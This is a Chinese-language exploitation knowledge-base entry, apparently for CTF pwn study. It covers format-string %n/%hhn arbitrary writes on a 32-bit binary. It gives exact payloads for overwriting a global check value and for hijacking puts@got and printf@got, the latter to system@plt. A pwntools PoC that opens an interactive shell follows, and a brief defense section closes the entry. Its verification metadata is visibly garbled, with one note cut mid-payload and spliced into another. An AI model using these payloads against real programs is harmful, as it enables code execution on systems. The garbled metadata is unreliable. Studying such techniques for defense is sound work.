---
id: binary-pwn-format-string-n-magic-overwrite-got-hijack-fmtstr-payload
title: 格式化字符串 %n 任意写四连：%n/%hhn 改写全局 magic 或 fmtstr_payload 覆写 GOT 劫持函数调用
type: scenario
domain: binary
path: binary/pwn/format-string
technique: format-string-n-magic-overwrite-and-got-hijack
tags:
- pwn
- format-string
- arbitrary-write
- got-hijack
- i386
- fmtstr-payload
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-18'
updated: '2026-12-18'
verification:
  verified_by: V1371
  verified_at: '2026-12-18T17:48:39+08:00'
  notes: 已对照原文文字核对：参数偏移第 7、magic=0x0804A038、payload1 %0214c%7已对照原文文字核对：AAAA 位于第 10 个参数、p32(0x804A048)+'#'+'%10'+'#' 泄 4 字节 u32 回填、偶发失败因随机数占 8 字节、fmtstr_payload(10,{p_pwd:1}) 改值路线均一致。 写 218、payload2 四个 %hhn 宽度写 0xFACEB00C、fmtstr_payload(7,{putsgot:catflag 0x080485f6})、putsgot→0x0804858B 且 printfgot→systemplt 0x08048410 均一致。
url: /docs/binary/pwn/format-string/binary-pwn-format-string-n-magic-overwrite-got-hijack-fmtstr-payload/
draft: false
kb_aliases:
- 格式化字符串改全局 magic
- '%hhn 写大数 0xFACEB00C'
- fmtstr_payload 覆写 GOT
- 格式化字符串 GOT 劫持到后门/system@plt
---

## 一句话结论

栈上格式化字符串（参数偏移如第 7 位）配合 `%n` 是任意写：既可用 `%<n>c%7$n` 把全局校验值 `magic` 改成小数（如 218）、用 4 个 `%hhn` 把地址 `magic..magic+3` 逐字节写成大数（如 `0xFACEB00C`），也可用 `fmtstr_payload(7, {...})` 直接覆写 `puts@got` 为后门函数地址，或把 `puts@got` 改到 main 的 read 处、`printf@got` 改为 `system@plt` 从而把 `printf(buf)` 变成 `system(buf)` 拿 shell。

## 原理

- `%n` 把“已打印字符数”写到对应参数指向的地址；在 32 位下把目标地址 `p32(addr)` 放在格式串开头、在栈上参数槽第 N 个，就能用 `%<k>c%N$n` 写到该地址。
- 写小值：地址 4 字节已在输出计数里，要让 `magic` 变成 218 就补 `214` 个字符：`%0214c%7$n`（4+214=218）。
- 写大值：`%n` 一次写 4 字节受输出量限制；用 `%hhn` 分四次写低地址到高地址的每个字节：先把 `magic` 到 `magic+3` 四个地址放进格式串开头（共 16 字节），再按“累积字符数对 256 取低字节”依次选宽度：`%252c%7$hhn`（16+252=268→0x0c）→ `%164c%8$hhn`（432→0xb0）→ `%30c%9$hhn`（462→0xce）→ `%44c%10$hhn`（506→0xfa）得到 `0xFACEB00C`（即十进制 -87117812）。
- pwntools 的 `fmtstr_payload(offset, {addr: value})` 会自动生成上述地址排布与宽度计算，也可忽略字节序与进位细节。
- GOT 覆写：Partial RELRO 下 GOT 可写。把 `puts@got` 改成程序里现成的 `catflag`/后门函数地址，后续 `puts("...")` 即跳去执行后门；或把 `printf@got` 改成 `system@plt`，此后 `printf(用户输入)` 等价 `system(用户输入)`（发送 `/bin/sh` 即拿 shell）；把 `puts@got` 改到 main 里的 read 附近可让流程回到可再输入的路径以便连续操作。

## 触发条件

- 32 位 ELF，用户输入直接作为格式串（栈上缓冲），能定位参数偏移 N（`AAAA.%p...` 数出）。
- 未开启 Full RELRO（GOT 可写）；地址固定（无 PIE）或已泄漏。
- 存在可被 `%n` 改写的比较变量（magic）或可劫持的 GOT 项（puts/printf 等）。

## 利用步骤

1. `AAAA.%p.%p...` 定位偏移（本例第 7 位即 `0x41414141`）。
2. 方案 A（小值）：发 `p32(magic) + '%0214c%7$n'` → magic=218 通过比较。
3. 方案 B（大值）：发 `p32(magic)+p32(magic+1)+p32(magic+2)+p32(magic+3) + '%252c%7$hhn%164c%8$hhn%30c%9$hhn%44c%10$hhn'` → magic=0xFACEB00C。
4. 方案 C：`fmtstr_payload(7, {puts@got: catflag_addr})`，随后程序的 `puts(...)` 调到后门。
5. 方案 D：`fmtstr_payload(7, {puts@got: main_read_addr, printf@got: system@plt})`，再发送 `/bin/sh` 让 `printf("/bin/sh")` 变 `system("/bin/sh")`。
6. 发送 payload 后观察输出/交互。

## PoC

```python
from pwn import *
context(arch='i386', os='linux')
p = process('./chall')
magic = 0x0804a038; putsgot = 0x0804a018; printfgot = 0x0804a010
catflag = 0x080485f6; systemplt = 0x08048410; main_read = 0x0804858b

# A. 小值 218
payload1 = p32(magic) + b'%0214c%7$n'
# B. 大值 0xFACEB00C (=-87117812) 四字节逐写
payload2  = p32(magic) + p32(magic+1) + p32(magic+2) + p32(magic+3)
payload2 += b'%252c%7$hhn' + b'%164c%8$hhn' + b'%30c%9$hhn' + b'%44c%10$hhn'
# B'. 等价：fmtstr_payload(7, {magic: 0xFACEB00C})
# C. puts@got -> catflag
payload3 = fmtstr_payload(7, {putsgot: catflag})
# D. puts@got -> main 的 read 处；printf@got -> system@plt
payload4 = fmtstr_payload(7, {putsgot: main_read, printfgot: systemplt})

p.recvuntil(b'Give me magic :')
p.sendline(payload4)
p.interactive()
```

## 变体与关联

- 变体：非栈上格式串借 ebp 指针链写 GOT（[[binary-pwn-format-string-nonstack-pointer-chain-got-overwrite]]）；或改 `exit@got`/`.fini_array`/`__malloc_hook` 等（[[binary-pwn-format-string-got-hijack]]、[[binary-pwn-format-string-malloc-hook-one-gadget]]）。
- 变体：64 位下用 `%hn`/分字节写，注意地址含 `\x00` 时需把目标地址放到格式串末尾（[[binary-pwn-format-string-64bit-address-appended-align-ascending-write]]）。
- 关联：[[binary-pwn-format-string-global-key-gate-two-hn-rwx-page-shellcode]]（改全局 key 过门禁触发 shellcode 执行）、[[binary-pwn-format-string-one-shot-stack-return-address-two-n-writes]]。

## 检测与防御

- 防御：使用固定格式串，杜绝用户输入直接当 printf 格式串；开启 Full RELRO（GOT 只读）+ PIE + ASLR + Canary；编译加 `-D_FORTIFY_SOURCE=2 -Wformat-security`。
- 检测：代码审计找 `printf(user_buf)`/`fprintf(f, user_buf)` 类调用；运行时告警输出中大量 `%p`/`%n`/`%hhn` 组合；监控 GOT 区域被写入。
